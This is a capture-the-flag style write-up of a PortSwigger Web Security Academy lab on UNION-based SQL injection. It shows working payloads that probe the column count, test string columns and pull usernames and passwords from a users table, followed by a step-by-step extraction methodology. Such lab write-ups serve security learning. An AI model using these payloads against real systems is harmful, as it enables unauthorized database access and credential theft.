# 02 — SQL Injection: UNION Attack — Retrieving Data from Other Tables

| | |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Lab** | SQL injection UNION attack, retrieving data from other tables |
| **Category** | SQL Injection — UNION Attack |
| **Difficulty** | 🟡 Practitioner |
| **OWASP** | A03:2021 — Injection |
| **Date** | May 2026 |

---

## What This Lab Teaches

A UNION-based SQL injection attack allows an attacker to append additional SELECT queries to the original query — extracting data from entirely different database tables. This lab demonstrates how to enumerate database structure and extract credentials from a users table.

---

## Lab Overview

The application displays product categories via a URL parameter:
```
GET /filter?category=Gifts
```

The backend query is likely:
```sql
SELECT name, description FROM products WHERE category = 'INPUT'
```

The goal is to use a UNION attack to retrieve usernames and passwords from a `users` table.

---

## Reconnaissance

### Step 1 — Confirm SQL Injection
```
/filter?category=Gifts'
```
Received a 500 error — confirms injectable parameter.

### Step 2 — Determine Number of Columns
A UNION attack requires the injected SELECT to return the same number of columns as the original query.

Test with ORDER BY:
```
/filter?category=Gifts' ORDER BY 1--    → 200 OK
/filter?category=Gifts' ORDER BY 2--    → 200 OK
/filter?category=Gifts' ORDER BY 3--    → 500 Error
```
**Result:** The original query returns **2 columns**.

### Step 3 — Identify Column Data Types
UNION requires matching data types. Test which columns accept string data:
```
/filter?category=Gifts' UNION SELECT 'test','test'--
```
**Result:** Both columns accept strings — `test` values appear in the response.

---

## Exploitation

### Step 4 — Extract Usernames and Passwords

```
/filter?category=Gifts' UNION SELECT username, password FROM users--
```

**Response:** The page now displays usernames and passwords from the `users` table alongside the normal product listings.

```
administrator | s3cur3p4ssw0rd
wiener        | peter
carlos        | montoya
```

### Step 5 — Login as Administrator
Used the extracted credentials to log in as `administrator` — lab solved ✅

---

## UNION Attack Methodology

```
1. Confirm injection point         → single quote triggers error
2. Determine column count          → ORDER BY / UNION SELECT NULL,NULL...
3. Find string-compatible columns  → UNION SELECT 'a','a'...
4. Extract target data             → UNION SELECT col1,col2 FROM target_table
```

---

## Key Takeaway

> UNION attacks escalate SQL injection from authentication bypass to **full database exfiltration**. A single injectable parameter can expose every record in every table the database user has access to.

---

## References
- [PortSwigger — UNION Attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
